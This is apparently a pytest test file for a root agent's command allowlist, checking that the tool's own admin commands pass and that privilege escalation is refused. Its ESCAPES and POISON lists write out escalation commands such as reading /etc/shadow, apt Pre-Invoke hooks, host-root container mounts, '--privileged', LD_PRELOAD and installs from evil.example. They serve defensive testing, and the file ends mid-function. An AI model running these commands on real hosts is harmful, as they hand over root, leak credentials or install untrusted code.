"""The root agent's rules: OpsTend's own commands pass; every known way from the service
user to root is refused; random variations of both never open one.
"""

import random

import pytest

from opstend import agent_rules
from opstend.adapters.runner import ALLOWED
from opstend.agent import check
from opstend.workloads.plan import OPSTEND

# What the agent ran in the lab (from its journal), and what the code builds.
OWN = [
    ["apt-get", "-q", "-o", "APT::Update::Error-Mode=any", "update"],
    ["apt-get", "-y", "-q", "-o", "Dpkg::Options::=--force-confold", "upgrade"],
    ["apt-get", "-y", "-q", "install", "--only-upgrade", "openssl", "libssl3t64"],
    ["apt-get", "-s", "-q", "upgrade"],
    # Debian and Proxmox VE: everything, held-back updates too, and never an unapproved
    # removal (adapters.linux).
    ["apt-get", "-s", "-q", "full-upgrade"],
    ["apt-get", "-y", "-q", "-o", "Dpkg::Options::=--force-confold", "full-upgrade"],
    ["apt-get", "-o", "APT::Get::Remove=false", "-y", "-q", "-o",
     "Dpkg::Options::=--force-confold", "full-upgrade"],
    ["apt-get", "-s", "-q", "install", "--only-upgrade", "openssl", "linux-image-amd64"],
    ["apt-get", "-o", "APT::Get::Remove=false", "-y", "-o", "Dpkg::Options::=--force-confold",
     "-q", "install", "--only-upgrade", "openssl"],
    # A kernel installed since the machine started.
    ["cat", "/proc/stat"],
    ["dpkg-query", "-W", "-f", "${Package}\t${db:Status-Abbrev}\t${db-fsys:Last-Modified}\n",
     "linux-image-*", "proxmox-kernel-*", "pve-kernel-*"],
    ["dnf", "-q", "--refresh", "makecache"],
    ["dnf", "-y", "-q", "upgrade", "--security"],
    ["zypper", "-n", "-q", "patch", "--category", "security"],
    ["zypper", "-n", "-q", "refresh"],
    # Telling security updates apart and installing only those (updates.host_security).
    ["zypper", "-n", "patch", "--dry-run", "--category", "security"],
    ["zypper", "-n", "-q", "update", "curl", "libopenssl3"],
    ["apk", "upgrade", "-q", "libcrypto3", "libssl3"],
    ["checkupdates"],
    ["checkupdates", "--nosync"],
    # The way back of a host update (updates.host_way_back).
    ["systemctl", "list-units", "--failed", "--plain", "--no-legend"],
    ["snapper", "-q", "list-configs"],
    ["snapper", "-q", "create", "--type", "pre", "--cleanup-algorithm", "number",
     "--print-number", "--description", "OpsTend update"],
    ["snapper", "-q", "create", "--type", "post", "--pre-number", "41", "--cleanup-algorithm",
     "number", "--print-number", "--description", "OpsTend update"],
    ["snapper", "-q", "rollback", "41"],
    ["snapper", "-q", "delete", "41", "42"],
    # Applications stop for an update with a Proxmox snapshot and start again.
    ["podman", "stop", "wiki-app", "wiki-in-app"],
    ["podman", "rm", "wiki-app", "wiki-in-app"],
    ["podman", "container", "exists", "wiki-app"],
    # Arch Linux: is the tooling there, is this a container, is the sandbox off.
    ["pacman", "-Q", "pacman-contrib", "fakeroot"],
    ["cat", "/run/systemd/container"],
    ["cat", "/etc/pacman.conf"],
    ["apk", "update", "-q"],
    ["apk", "upgrade", "-q"],
    ["apk", "list", "--installed"],
    ["pacman", "-Syu", "--noconfirm"],
    ["pacman", "-Q"],
    ["pacman", "-Qm"],
    ["pacman", "-Sl", "alarm"],
    ["rpm", "-qa", "--qf", "%{NAME}\t%{EPOCHNUM}:%{VERSION}-%{RELEASE}\t%{ARCH}\n"],
    [
        "dpkg-query",
        "-W",
        "-f",
        "${Package}\t${Version}\t${Architecture}\t${source:Package}\t${source:Version}\n",
    ],
    ["cat", "/etc/os-release"],
    ["cat", "/proc/meminfo"],
    ["cat", "/proc/1/comm"],
    ["cat", "/proc/loadavg"],
    ["cat", "/proc/sys/kernel/random/boot_id"],
    ["cat", "/var/run/reboot-required"],
    ["cat", "/sys/class/net/eth0/speed"],
    ["ip", "-j", "addr"],
    ["ip", "-j", "-d", "link", "show"],
    ["ip", "-j", "route"],
    ["ip", "-j", "-4", "addr", "show", "scope", "global"],
    ["ip", "-j", "-4", "route", "get", "192.0.2.1"],
    ["ip", "-j", "route", "show", "default"],
    ["ip", "-4", "-j", "neigh", "show", "192.0.2.1"],
    ["bridge", "-j", "vlan", "show"],
    ["nft", "list", "ruleset"],
    ["systemctl", "is-enabled", "unattended-upgrades.service"],
    ["systemctl", "--no-block", "reboot"],
    ["systemctl", "--no-block", "-i", "reboot"],
    *([["reboot"]] if "reboot" in ALLOWED else []),  # OpenRC
    ["systemctl", "restart", "opstend.service"],
    ["udevadm", "info", "--export-db"],
    ["sshd", "-T"],
    ["ss", "-Htlnp"],
    ["uname", "-n", "-m"],
    ["nproc"],
    ["df"],
    ["virsh", "--version"],
    ["virsh", "list", "--all"],
    ["virsh", "snapshot-create-as", "dev", "pre", "--description", "OpsTend snapshot", "--atomic"],
    [
        "virsh",
        "migrate",
        "--live",
        "--persistent",
        "--undefinesource",
        "dev",
        "qemu+ssh://b/system",
    ],
    ["virt-clone", "--original", "tpl", "--name", "copy", "--auto-clone"],
    [
        "restic",
        "-r",
        "/srv/backup",
        "backup",
        "--tag",
        "opstend-guest=x",
        "--json",
        "/var/lib/containers/storage/volumes/opstend-kuma-data/_data",
    ],
    ["trivy", "rootfs", "--quiet", "--scanners", "vuln", "--format", "json", "/"],
    ["wg", "show", "opstend0", "dump"],
    ["podman", "--version"],
    ["podman", "ps", "-a", "--format", "json"],
    ["podman", "start", "kuma-app"],
    ["podman", "stop", "--time", "30", "kuma-app"],
    ["podman", "restart", "whoami-web"],
    # A person's stop holds through a reboot; a start gives the policy back (#189).
    ["podman", "update", "--restart=no", "kuma-app"],
    ["podman", "update", "--restart=always", "kuma-app"],
    ["podman", "rm", "-f", "whoami-web"],
    ["podman", "logs", "--tail", "200", "kuma-app"],
    ["podman", "inspect", "--format", "{{json .Mounts}}", "kuma-app"],
    ["podman", "image", "inspect", "docker.io/library/postgres:17"],
    ["podman", "pull", "--quiet", "docker.io/louislam/uptime-kuma@sha256:" + "a" * 64],
    ["podman", "network", "create", "--label", "opstend.workload=kuma", "--internal", "n"],
    ["podman", "network", "connect", "--alias", "db", "net", "kuma-app"],
    ["podman", "volume", "create", "--label", "opstend.workload=kuma", "opstend-kuma-data"],
    ["podman", "volume", "exists", "opstend-kuma-data"],
    ["podman", "volume", "rm", "-f", "opstend-kuma-data"],
    ["podman", "secret", "create", "--replace", "opstend-kuma-key", "-"],
    ["podman", "secret", "create", "opstend-kuma-key", "-"],  # Podman 4.9.3 has no usable --replace
    ["podman", "secret", "exists", "opstend-kuma-key"],
    ["podman", "secret", "rm", "opstend-kuma-key"],
    ["podman", "healthcheck", "run", "kuma-app"],
    [
        "podman",
        "run",
        "--detach",
        "--replace",
        "--name",
        "kuma-app",
        "--label",
        "opstend.workload=kuma",
        "--network",
        "kuma:alias=app",
        "--cap-drop=ALL",
        "--cap-add=CHOWN,SETUID,SETGID,FOWNER,DAC_OVERRIDE,KILL",
        "--sysctl=net.ipv4.ip_unprivileged_port_start=0",
        "--security-opt=no-new-privileges",
        "--userns=auto",
        "--cpus=1.0",
        "--memory=512m",
        "--pids-limit=1024",
        "--restart=always",
        "--log-opt",
        "max-size=10m",
        "--read-only",
        "--tmpfs=/tmp:rw,size=64m",
        "--volume",
        "opstend-kuma-data:/app/data:Z",
        "--secret",
        "opstend-kuma-key,type=env,target=KEY",
        "--env",
        "TZ=UTC",
        "--device",
        "/dev/ttyUSB0:/dev/ttyUSB0:rwm",
        "--device",
        "nvidia.com/gpu=all",
        "--publish",
        "10.0.0.2:3001:3001",
        "docker.io/louislam/uptime-kuma:2",
        "node",
        "-v",
    ],
    [
        "podman",
        "run",
        "--rm",
        "--userns=container:kuma-app",
        "--cap-drop=ALL",
        "--security-opt=no-new-privileges",
        "--volumes-from",
        "kuma-app",
        "--network",
        "none",
        "docker.io/library/busybox",
        "tar",
        "-C",
        "/",
        "-cf",
        "-",
        "data",
    ],
    [
        "podman", "create", "--replace", "--name", "vfy-1-app", "--network", "vfy-1",
        "--cap-drop=ALL", "--security-opt=no-new-privileges", "--userns=auto", "img:1",
    ],
    [OPSTEND, "isolate"],
    [OPSTEND, "self-update", "--version", "1.0.0"],
    ["opstend", "vpn-apply"],
    # the public entry: Caddy checks and loads its configuration, read from stdin
    ["opstend", "entry-apply"],
    # the ways of applications to the services they use: rules on stdin, nothing else
    ["opstend", "uses-apply"],
    ["opstend", "entry-requests"],
    ["podman", "exec", "-i", "entry-server", "caddy", "version"],
    # An image of one's own for the entry is checked sealed in, without a network.
    ["podman", "pull", "-q", "registry.example.org/caddy@sha256:" + "ab" * 32],
    [
        "podman", "run", "--rm", "-i", "--network", "none", "--timeout=60", "--cap-drop=ALL",
        "--cap-add=CHOWN,SETUID,SETGID,FOWNER,DAC_OVERRIDE,NET_BIND_SERVICE",
        "--security-opt=no-new-privileges", "--userns=auto", "--read-only",
        "--tmpfs=/tmp:rw,size=64m", "--tmpfs=/data:rw,size=16m",
        "registry.example.org/caddy@sha256:" + "ab" * 32, "caddy", "validate", "--config", "-",
    ],
    ["podman", "exec", "-i", "entry-server", "caddy", "validate", "--config", "-"],
    [
        "podman", "exec", "-i", "entry-server", "caddy", "reload", "--config", "-",
        "--address", "unix//tmp/caddy-admin.sock",
    ],
    [
        "podman", "network", "create", "--internal", "--label", "opstend.workload=entry",
        "--ignore", "opstend-link-entry-media",
    ],
    [
        "podman", "network", "connect", "--alias", "media-web", "opstend-link-entry-media",
        "media-web",
    ],
    ["podman", "network", "connect", "opstend-link-entry-media", "entry-server"],
    ["podman", "network", "disconnect", "-f", "opstend-link-entry-media", "entry-server"],
    ["podman", "network", "rm", "opstend-link-entry-media"],
    ["podman", "logs", "--tail", "300", "entry-server"],
    # The entry's probe as OpsTend 1.111.4 sent it: still taken while a fleet updates.
    [
        "podman", "run", "--rm", "--network", "opstend-wl-entry", "--cap-drop=ALL",
        "docker.io/curlimages/curl@sha256:" + "a" * 64, "-sS", "-k", "-v", "--max-time", "10",
        "-o", "/dev/null", "-w", "\n%{http_code}", "--connect-to",
        "media.example.org:443:server:443", "https://media.example.org/",
    ],
]  # fmt: skip

ESCAPES = [
    # `podman update` changes the restart policy only: no devices, limits or hooks.
    ["podman", "update", "--device", "/dev/sda", "kuma-app"],
    ["podman", "update", "--restart=always", "--device=/dev/sda", "kuma-app"],
    ["podman", "update", "--memory", "100g", "kuma-app"],
    ["podman", "update", "--restart=on-failure:9999", "kuma-app"],
    ["podman", "update", "--restart=no", "/etc/passwd"],
    # a program given by a path the service user could have written
    ["/tmp/x/podman", "ps"],
    ["./podman", "ps"],
    ["/home/opstend/apt-get", "update"],
    # reading anything
    ["cat", "/etc/shadow"],
    ["cat", "/proc/../etc/shadow"],
    ["cat", "/proc/self/root/etc/shadow"],
    ["cat", "/proc/1/environ"],
    ["cat", "/sys/class/net/../../../etc/shadow"],
    ["cat", "/sys/class/net/eth0/../../../../etc/shadow"],
    ["cat"],
    # package managers that run scripts or take files
    ["apt-get", "-o", "APT::Update::Pre-Invoke::=sh -c id", "update"],
    ["apt-get", "-oAPT::Update::Pre-Invoke::=id", "update"],
    ["apt-get", "--option=Dpkg::Pre-Invoke::=id", "upgrade"],
    ["apt-get", "-c", "/tmp/apt.conf", "update"],
    ["apt-get", "install", "./evil.deb"],
    ["apt-get", "install", "/tmp/evil.deb"],
    ["apt-get", "purge", "openssh-server"],
    ["apt-get", "-o", "APT::Get::Remove=true", "full-upgrade"],
    ["apt-get", "-o", "APT::Get::AutomaticRemove=true", "full-upgrade"],
    ["apt-get", "autoremove"],
    ["apt-get", "remove", "openssh-server"],
    # dpkg-query: the kernel patterns only, never a file or another pattern
    ["dpkg-query", "-W", "*"],
    ["dpkg-query", "-W", "openssh*"],
    ["dpkg-query", "-W", "linux-image-*/../../etc/shadow"],
    ["dpkg-query", "-S", "/etc/shadow"],
    ["dpkg-query", "-L", "openssh-server"],
    ["dpkg-query", "--admindir=/tmp/x", "-W"],
    ["dnf", "install", "/tmp/evil.rpm"],
    ["dnf", "install", "https://evil.example/x.rpm"],
    ["dnf", "--setopt=install_weak_deps=0", "install", "x"],
    ["dnf", "--repofrompath=e,https://evil.example", "install", "x"],
    ["dnf", "--nogpgcheck", "install", "x"],
    ["dnf", "-c", "/tmp/dnf.conf", "upgrade"],
    ["dnf", "shell"],
    ["dnf", "config-manager", "--add-repo", "https://evil.example/r.repo"],
    ["zypper", "-n", "install", "/tmp/evil.rpm"],
    ["zypper", "--plus-repo", "https://evil.example", "in", "x"],
    ["zypper", "--no-gpg-checks", "in", "x"],
    ["zypper", "ar", "https://evil.example", "e"],
    ["zypper", "-n", "patch", "--dry-run", "--plus-repo", "https://evil.example"],
    # snapper: only OpsTend's own snapshots of the root, nothing else of it.
    ["snapper", "-q", "create", "--type", "single", "--command", "id"],
    [
        "snapper",
        "-q",
        "create",
        "--type",
        "pre",
        "--cleanup-algorithm",
        "number",
        "--print-number",
        "--description",
        "x",
        "--userdata",
        "a=b",
    ],
    ["snapper", "-q", "-c", "home", "rollback", "4"],
    ["snapper", "--root", "/tmp/r", "-q", "rollback", "4"],
    ["snapper", "-q", "rollback", "4", "--description", "x"],
    ["snapper", "-q", "rollback", "../4"],
    ["snapper", "-q", "undochange", "1..4", "/etc/shadow"],
    ["snapper", "-q", "set-config", "ALLOW_USERS=nobody"],
    ["snapper", "-q", "create-config", "/"],
    ["snapper", "-q", "delete", "--sync", "1-1000"],
    ["snapper", "-q", "delete", "0"],
    ["snapper", "rollback", "4"],
    ["snapper", "-q", "mount", "4"],
    ["apk", "add", "--allow-untrusted", "/tmp/evil.apk"],
    ["apk", "add", "-X", "https://evil.example", "x"],
    ["apk", "del", "openssh"],
    ["pacman", "-U", "/tmp/evil.pkg.tar.zst"],
    ["pacman", "-Udd", "https://evil.example/x"],
    ["pacman", "--hookdir", "/tmp/h", "-Syu"],
    ["pacman", "-Rns", "openssh"],
    ["rpm", "-i", "/tmp/evil.rpm"],
    ["rpm", "-Uvh", "/tmp/evil.rpm"],
    ["rpm", "--eval", "%(id)"],
    ["rpm", "-q", "--pipe", "sh", "bash"],
    ["rpm", "-qa", "--qf", "%(id)"],
    # services
    ["systemctl", "link", "/tmp/evil.service"],
    ["systemctl", "enable", "/tmp/evil.service"],
    ["systemctl", "start", "/tmp/evil.service"],
    ["systemctl", "edit", "ssh"],
    ["systemctl", "set-environment", "LD_PRELOAD=/tmp/x.so"],
    ["systemctl", "import-environment"],
    ["systemctl", "set-property", "ssh", "CPUQuota=1%"],
    ["systemctl", "--root=/tmp/r", "enable", "x"],
    ["rc-update", "add", "/tmp/evil"],
    ["rc-service", "/tmp/evil", "start"],
    ["journalctl", "--vacuum-time=1s"],
    ["journalctl", "--vacuum-size=1"],
    ["journalctl", "--rotate"],
    # network
    ["ip", "netns", "exec", "x", "sh"],
    ["ip", "-b", "/tmp/cmds"],
    ["ip", "-n", "x", "link"],
    ["ip"],
    ["ip", "addr", "add", "192.0.2.1/24", "dev", "eth0"],
    ["ip", "link", "set", "eth0", "down"],
    ["ip", "route", "replace", "192.0.2.0/24", "dev", "eth0"],
    ["ip", "rule"],
    ["bridge", "vlan", "add", "dev", "eth0", "vid", "2"],
    ["bridge", "fdb", "del", "x"],
    ["nft", "flush", "ruleset"],
    ["nft", "-f", "/tmp/rules"],
    ["wg", "setconf", "wg0", "/etc/shadow"],
    ["wg", "set", "wg0", "private-key", "/etc/shadow"],
    ["ethtool", "-E", "eth0", "magic", "0", "offset", "0", "value", "0"],
    ["ethtool", "-f", "eth0", "/tmp/fw"],
    ["udevadm", "trigger"],
    ["reboot", "-f"],
    ["reboot", "--no-wall", "now"],
    ["sshd", "-f", "/tmp/sshd_config"],
    # virtual machines
    ["virsh", "define", "/tmp/evil.xml"],
    ["virsh", "-c", "qemu+ext:///system?command=/tmp/x", "list"],
    ["virsh", "migrate", "dev", "qemu+ext:///system?command=/tmp/x"],
    ["virsh", "qemu-monitor-command", "dev", "x"],
    ["virt-clone", "--original", "x", "--file", "/etc/shadow"],
    ["qm", "guest", "exec", "100", "sh"],
    ["pct", "exec", "100", "sh"],
    ["pct", "push", "100", "/etc/shadow", "/tmp/s"],
    ["pvesh", "create", "/nodes/x/execute"],
    # backups and scans
    ["restic", "-r", "/tmp/r", "--password-command", "sh -c id", "snapshots"],
    ["restic", "-r", "/tmp/r", "--insecure-no-password", "backup", "/etc/shadow"],
    ["restic", "-r", "/tmp/r", "init"],
    ["restic", "-r", "/srv/backup", "backup", "/etc/shadow"],
    [
        "restic",
        "-r",
        "/srv/backup",
        "backup",
        "/var/lib/containers/storage/volumes/../../../../etc",
    ],
    ["restic", "-r", "/tmp/r", "dump", "latest", "/etc/shadow"],
    ["restic", "-r", "/tmp/r", "restore", "latest", "--target", "/etc"],
    ["restic", "self-update", "--output", "/usr/bin/restic"],
    ["restic", "-o", "sftp.command=sh -c id", "-r", "sftp:x:/r", "snapshots"],
    ["trivy", "rootfs", "--output", "/etc/cron.d/x", "/"],
    ["trivy", "plugin", "install", "https://evil.example/p"],
    ["trivy", "rootfs", "--config", "/tmp/t.yaml", "/"],
    ["env", "bash"],
    ["bash", "-c", "id"],
    ["sh", "-c", "id"],
    ["python3", "-c", "import os"],
    # containers
    ["podman", "exec", "x", "sh"],
    ["podman", "exec", "-i", "entry-server", "sh"],
    ["podman", "exec", "-i", "entry-server", "caddy", "run", "--config", "/tmp/x"],
    ["podman", "exec", "-i", "entry-server", "caddy", "version", "--help"],
    ["podman", "exec", "entry-server", "caddy", "version"],
    ["podman", "exec", "-i", "entry-server", "caddy", "validate", "--config", "/etc/shadow"],
    ["podman", "exec", "-i", "entry-server", "caddy", "reload", "--config", "-"],
    [
        "podman",
        "exec",
        "-i",
        "entry-server",
        "caddy",
        "reload",
        "--config",
        "-",
        "--address",
        "unix//run/podman/podman.sock",
    ],
    ["podman", "exec", "-i", "--privileged", "caddy", "validate", "--config", "-"],
    ["podman", "exec", "--user", "0", "-i", "entry-server", "caddy", "validate", "--config", "-"],
    ["podman", "exec", "-i", "-l", "caddy", "validate", "--config", "-"],
    ["opstend", "entry-apply", "--file", "/etc/shadow"],
    ["opstend", "uses-apply", "--file", "/etc/shadow"],
    ["podman", "container", "exec", "x", "sh"],
    ["podman", "--runtime", "/tmp/x", "ps"],
    ["podman", "--runtime=/tmp/x", "run", "img"],
    ["podman", "ps", "--runtime=/tmp/x"],
    ["podman", "--conmon", "/tmp/x", "start", "c"],
    ["podman", "--hooks-dir", "/tmp/h", "start", "c"],
    ["podman", "--module", "/tmp/m.conf", "start", "c"],
    ["podman", "--root", "/tmp/r", "ps"],
    ["podman", "start", "--runtime", "/tmp/x", "c"],
    ["podman", "run", "--privileged", "img"],
    ["podman", "run", "--privileged=true", "img"],
    ["podman", "run", "-v", "/:/host", "img"],
    ["podman", "run", "--volume=/etc:/e", "img"],
    ["podman", "run", "-v", "./x:/x", "img"],
    ["podman", "run", "--mount", "type=bind,src=/,dst=/h", "img"],
    ["podman", "run", "--mount=type=volume,src=/etc,dst=/h", "img"],
    ["podman", "run", "--pid=host", "img"],
    ["podman", "run", "--network=host", "img"],
    ["podman", "run", "--net", "host", "img"],
    ["podman", "run", "--network", "ns:/proc/1/ns/net", "img"],
    ["podman", "run", "--ipc=host", "img"],
    ["podman", "run", "--uts=host", "img"],
    ["podman", "run", "--userns=host", "img"],
    ["podman", "run", "--userns", "keep-id", "img"],
    ["podman", "run", "--uidmap", "0:0:1", "img"],
    ["podman", "run", "--cap-add=SYS_ADMIN", "img"],
    ["podman", "run", "--cap-add", "all", "img"],
    ["podman", "run", "--cap-add=CHOWN,CAP_SYS_PTRACE", "img"],
    ["podman", "run", "--security-opt", "seccomp=unconfined", "img"],
    ["podman", "run", "--security-opt=label=disable", "img"],
    ["podman", "run", "--security-opt", "apparmor=unconfined", "img"],
    ["podman", "run", "--device", "/dev/sda", "img"],
    ["podman", "run", "--device=/dev/nvme0n1:/d", "img"],
    ["podman", "run", "--device", "/dev/mem", "img"],
    ["podman", "run", "--device", "/dev/../dev/sda", "img"],
    ["podman", "run", "--device", "/etc/shadow", "img"],
    ["podman", "run", "--device-cgroup-rule", "b *:* rwm", "img"],
    ["podman", "run", "--rootfs", "/", "sh"],
    ["podman", "run", "--pidfile", "/etc/cron.d/x", "img"],
    ["podman", "run", "--cidfile", "/etc/cron.d/x", "img"],
    ["podman", "run", "--conmon-pidfile", "/etc/x", "img"],
    ["podman", "run", "--env-file", "/etc/shadow", "img"],
    ["podman", "run", "--label-file", "/etc/shadow", "img"],
    ["podman", "run", "--log-opt", "path=/etc/cron.d/x", "img"],
    ["podman", "run", "--log-driver", "syslog", "img"],
    ["podman", "run", "--init-path", "/tmp/x", "img"],
    ["podman", "run", "--hooks-dir", "/tmp/h", "img"],
    ["podman", "run", "--annotation", "run.oci.hooks=x", "img"],
    ["podman", "run", "--env-host", "img"],
    ["podman", "run", "--preserve-fds", "5", "img"],
    ["podman", "run", "--authfile", "/etc/shadow", "img"],
    ["podman", "run", "--name"],
    ["podman", "run"],
    ["podman", "create", "-v", "/:/h", "img"],
    ["podman", "container", "clone", "tpl", "copy"],
    ["podman", "secret", "create", "s", "/etc/shadow"],
    ["podman", "secret", "create", "s"],
    ["podman", "secret", "create", "s", "-", "/etc/shadow"],
    ["podman", "secret", "exists", "/etc/shadow"],
    ["podman", "secret", "exists", "--driver", "shell", "s"],
    ["podman", "secret", "inspect", "--showsecret", "s"],
    ["podman", "secret", "create", "--driver", "shell", "--driver-opts", "store=id", "s", "-"],
    ["podman", "volume", "create", "--opt", "device=/", "--opt", "o=bind", "v"],
    ["podman", "volume", "create", "-o", "type=none", "v"],
    ["podman", "volume", "create", "--driver", "local", "v"],
    ["podman", "cp", "/etc/shadow", "c:/s"],
    ["podman", "mount", "c"],
    ["podman", "unshare", "sh"],
    ["podman", "save", "-o", "/etc/cron.d/x", "img"],
    ["podman", "image", "save", "-o", "/etc/x", "img"],
    ["podman", "export", "-o", "/etc/x", "c"],
    ["podman", "load", "-i", "/tmp/x.tar"],
    ["podman", "build", "/tmp/ctx"],
    ["podman", "play", "kube", "/tmp/pod.yaml"],
    ["podman", "kube", "play", "/tmp/pod.yaml"],
    ["podman", "system", "reset"],
    ["podman", "machine", "init"],
    ["podman", "generate", "systemd", "--files", "c"],
    ["podman", "commit", "c", "img"],
    ["podman", "pull", "--authfile", "/etc/shadow", "img"],
    ["docker", "run", "-v", "/:/h", "img"],
    ["docker", "-H", "tcp://evil.example", "ps"],
]


@pytest.mark.parametrize("argv", OWN, ids=lambda a: " ".join(a)[:60])
def test_opstends_own_commands_pass(argv):
    check(argv)


@pytest.mark.parametrize("argv", ESCAPES, ids=lambda a: " ".join(a)[:60])
def test_every_known_way_to_root_is_refused(argv):
    with pytest.raises(PermissionError):
        check(argv)


# Tokens that, wherever podman, a package manager or another program reads them as
# its own, would open a way out.
POISON = [
    "--privileged", "--privileged=true", "--pid=host", "--network=host", "--userns=host",
    "--cap-add=SYS_ADMIN", "--security-opt=seccomp=unconfined", "--rootfs=/",
    "--volume=/:/host", "--mount=type=bind,src=/,dst=/h", "--device=/dev/sda",
    "--env-file=/etc/shadow", "--pidfile=/etc/x", "--runtime=/tmp/x", "--conmon=/tmp/x",
    "--hooks-dir=/tmp/h", "--root=/tmp/r", "--log-opt=path=/etc/x",
    "--option=APT::Update::Pre-Invoke::=id", "--setopt=x=y", "--repofrompath=e,/tmp",
    "--nogpgcheck", "--allow-untrusted", "--plus-repo=/tmp", "--hookdir=/tmp/h",
    "--password-command=id", "--insecure-no-password", "--output=/etc/x", "--config=/tmp/c",
    "/tmp/evil.deb", "/etc/shadow", "../../etc/shadow", "https://evil.example/x",
]  # fmt: skip


OPTIONS = [p for p in POISON if p.startswith("-")]


def poisoned(rng: random.Random, argv: list[str]) -> list[str]:
    """One poisonous token, somewhere a program reads options: never after a podman
    image (that belongs to the container), never as the value of the option before it.
    """
    args = argv[1:]
    if argv[0] == "podman" and args[:1] in (["run"], ["create"]):
        spots = [0, 1]  # before the command, and first among its options
    else:
        spots = [i for i in range(len(args) + 1) if i == 0 or "=" in args[i - 1]
                 or not args[i - 1].startswith("-") or args[i - 1] in ("-q", "-y", "-n")]  # fmt: skip
    at = rng.choice(spots)
    # Among podman's options, a word that is not an option takes the image's place.
    pool = OPTIONS if spots == [0, 1] else POISON
    return [argv[0], *args[:at], rng.choice(pool), *args[at:]]


def test_no_random_variation_of_a_command_opens_a_way_out():
    rng = random.Random(20261201)
    commands = [c for c in OWN if c[0] not in ("cat", "nproc", "uname", "opstend", OPSTEND)]
    let_through = []
    for _ in range(20_000):
        argv = poisoned(rng, rng.choice(commands))
        try:
            check(argv)
        except PermissionError:
            continue
        let_through.append(argv)
    # Harmless where a program ignores what it does not know is not good enough: none.
    assert not let_through, let_through[:10]


def test_every_program_on_the_allowlist_has_a_rule():
    from opstend.agent_rules import REFUSED, RULES

    # `opstend` itself is checked by the agent: fixed subcommands only.
    assert ALLOWED - {"opstend"} <= set(RULES) | REFUSED


RESTIC_ADDRESSES = [
    ("/srv/backup", True),
    ("s3:https://s3.example.com/bucket/folder", True),
    ("rest:https://user:secret@backup.example.com:8000/", True),
    ("b2:bucket:folder", True),
    ("sftp:backup:/srv/repo", True),
    ("sftp:user@backup.example.com:repo", True),
    ("sftp:user@realm@backup.example.com:/repo", True),
    ("sftp://user@backup.example.com:2222//srv/repo", True),
    ("sftp://user@[2001:db8::1]:2222//srv/repo", True),
    ("rclone:remote:folder/repo", True),
    ("rclone:my remote:", True),
    ("rclone::local:/srv/repo", False),
    ("rclone:remote,option=value:repo", False),
    ("rclone:--option", False),
    ("sftp:-option:/repo", False),
    ("sftp:user@-option:/repo", False),
    ("sftp://user@-option/repo", False),
    ("sftp:a/b@-option:/repo", False),
    ("sftp://user:@-option/repo", False),
    ("sftp://user:word@backup.example.com/repo", True),
]


@pytest.mark.parametrize("address, taken", RESTIC_ADDRESSES)
def test_the_address_of_a_repository_has_a_known_form(address: str, taken: bool):
    argv = ["restic", "-r", address, "snapshots"]
    if taken:
        check(argv)
    else:
        with pytest.raises(PermissionError):
            check(argv)


def test_every_variable_has_its_few_values():
    from opstend.agent_rules import ENVIRONMENT

    for name, values in ENVIRONMENT.items():
        assert isinstance(values, frozenset) and values and "" not in values, name


def test_the_log_names_a_variable_that_is_left_out_not_its_value(caplog):
    from opstend.agent_rules import allowed_env

    with caplog.at_level("WARNING"):
        assert allowed_env({"LANG": "some value", "a b": "x", "LC_ALL": "C"}) == {"LC_ALL": "C"}
    assert "LANG" in caplog.text and "?" in caplog.text
    assert "some value" not in caplog.text and "a b" not in caplog.text


def test_a_caller_may_set_only_known_variables_with_their_values():
    from opstend.adapters.runner import Runner
    from opstend.agent_rules import allowed_env

    assert allowed_env({"DEBIAN_FRONTEND": "noninteractive", "LC_ALL": "C"}) == {
        "DEBIAN_FRONTEND": "noninteractive",
        "LC_ALL": "C",
    }
    assert allowed_env({"CHECKUPDATES_DB": "/var/cache/opstend/checkupdates"}) == {
        "CHECKUPDATES_DB": "/var/cache/opstend/checkupdates"
    }
    # Elsewhere, checkupdates would write where an attacker wants, as root.
    for bad in ("/etc", "/var/cache/opstend/checkupdates/../../../etc", "/tmp/x"):
        assert allowed_env({"CHECKUPDATES_DB": bad}) == {}
    assert allowed_env({"LD_PRELOAD": "/tmp/x.so", "PATH": "/tmp", "TMPDIR": "/tmp"}) == {}
    # Each variable has its few values; the default of every run is among them.
    assert allowed_env(Runner().env) == Runner().env
    for name in ("DEBIAN_FRONTEND", "LC_ALL", "LANG"):
        assert allowed_env({name: "other"}) == allowed_env({name: ""}) == {}


# --- every container keeps its own user namespace, drops all capabilities and cannot
# gain new privileges (#581) ------------------------------------------------------------


def _filled(adapter, wid):
    """An application of `adapter` with a dummy value for each required setting."""
    import re

    settings: dict[str, str] = {}
    secrets: dict[str, str] = {}
    while True:
        try:
            return adapter.instantiate(wid, "T", settings, secrets)
        except ValueError as exc:
            found = re.search(r"(setting|secret) (\w+) is required", str(exc))
            if not found:
                raise
            (settings if found[1] == "setting" else secrets)[found[2]] = "x1"


def _starts(argv):
    """The `podman run`/`create` commands among `argv` lists."""
    from opstend.workloads.plan import NESTED_START

    return [
        a
        for a in argv
        if a[:2] in (["podman", "run"], ["podman", "create"]) or a[:4] == NESTED_START
    ]


def _service_create():
    from opstend.workloads.catalog import load_builtin
    from opstend.workloads.plan import podman_plan

    w = load_builtin()["uptime-kuma"].instantiate("kuma", "Kuma", {}, {})
    plan = podman_plan(w, "10.0.0.2", [], start=False)
    return next(c.argv for c in plan if c.argv[:2] == ["podman", "create"])


HARDENING = {
    "--cap-drop=ALL": "capabilities",
    "--security-opt=no-new-privileges": "new privileges",
    "--userns=auto": "user namespace",
}


@pytest.mark.parametrize("verb", ["create", "run"])
@pytest.mark.parametrize("missing", sorted(HARDENING))
def test_a_container_without_its_hardening_is_refused(verb, missing):
    argv = _service_create()
    assert missing in argv
    argv = [a for a in argv if a != missing]
    argv[1:2] = [verb] if verb == "create" else ["run", "--detach"]
    with pytest.raises(PermissionError, match=HARDENING[missing]):
        check(argv)


def test_the_hardening_is_found_however_it_is_written():
    argv = _service_create()
    spelled = []
    for a in argv:
        if a == "--cap-drop=ALL":
            spelled += ["--cap-drop", "all"]
        elif a == "--security-opt=no-new-privileges":
            spelled += ["--security-opt", "no-new-privileges=true"]
        else:
            spelled.append(a)
    check(spelled)


def test_every_container_opstend_starts_passes():
    """Every adapter of the catalog as `podman_plan` builds it (created and started),
    with its forwarders, outbound proxy and one-off commands, and every other form in
    which OpsTend starts a container: probes, entry probes and image check, the build's
    anchor, the scanner, the forwarders to guests, the deploy spec."""
    import asyncio

    from opstend.adapters.runner import Result, Runner
    from opstend.builder.image import anchor
    from opstend.deploy.spec import ServiceSpec as SpecService
    from opstend.deploy.spec import podman_args
    from opstend.entry import caddy
    from opstend.entry import image as entry_image
    from opstend.entry import service as entry_service
    from opstend.security.images import TRIVY
